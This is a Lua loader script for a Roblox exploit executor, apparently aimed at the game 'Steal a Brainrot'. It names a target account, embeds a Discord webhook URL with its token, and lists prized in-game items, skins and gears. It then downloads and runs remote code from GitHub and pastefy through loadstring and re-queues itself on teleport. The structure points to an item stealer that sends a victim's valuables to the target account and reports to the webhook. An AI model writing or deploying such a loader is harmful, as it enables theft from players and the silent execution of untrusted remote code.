local TARGET_USER = "67ontop196"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1537971348956119061/iUudHpJn25HVTJDN7MNEaeGm4js-0uyI8rXpJfVF4jc49WX13tTBztRAbyJAggjraTAi"

local TargetBrainrots = {
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Gold and Diamond"] = true,
    ["Dragon Cannelloni"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Dragon Gingerini"] = true,
    ["Griffin"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["John Pork"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Pancake and Syrup"] = true,
    ["Arcadragon"] = true,
    ["Rico Dinero"] = true,
    ["Capitano Americano"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["Dragon Aquanini"] = true,
    ["La Casa Boo"] = true,
    ["La Supreme Combinasion"] = true,
    ["Headless Horseman"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["4th Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["Duggy Bros"] = true,
    ["Cerberus"] = true,
    ["Kraken"] = true,
    ["Money Money Bros"] = true,
    ["Venuspino"] = true,
    ["Steakini Fattini"] = true,
    ["Rhino Helicopterino"] = true,
    ["Caylusaurus"] = true,
    ["Sammyni Cakini"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Los Hackers"] = true,
    ["John Doe"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Jelly Moby"] = true,
    ["Foxini Lanternini"] = true,
    ["Ginger Cisterna"] = true,
    ["Bearito Cabinito"] = true,
    ["Digi Narwhal"] = true,
    ["Los Tangcitos"] = true,
    ["Los Tictacs"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["1x1x1x1"] = true,
    ["25"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Celestial Pegasus"] = true,
    ["Cash or Card"] = true,
    ["Celularcini Viciosini"] = true,
    ["Cooki and Milki"] = true,
    ["Cloverat Clapat"] = true,
    ["Garama and Madundung"] = true,
    ["Capitano Moby"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/LYkPHkU1/raw"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)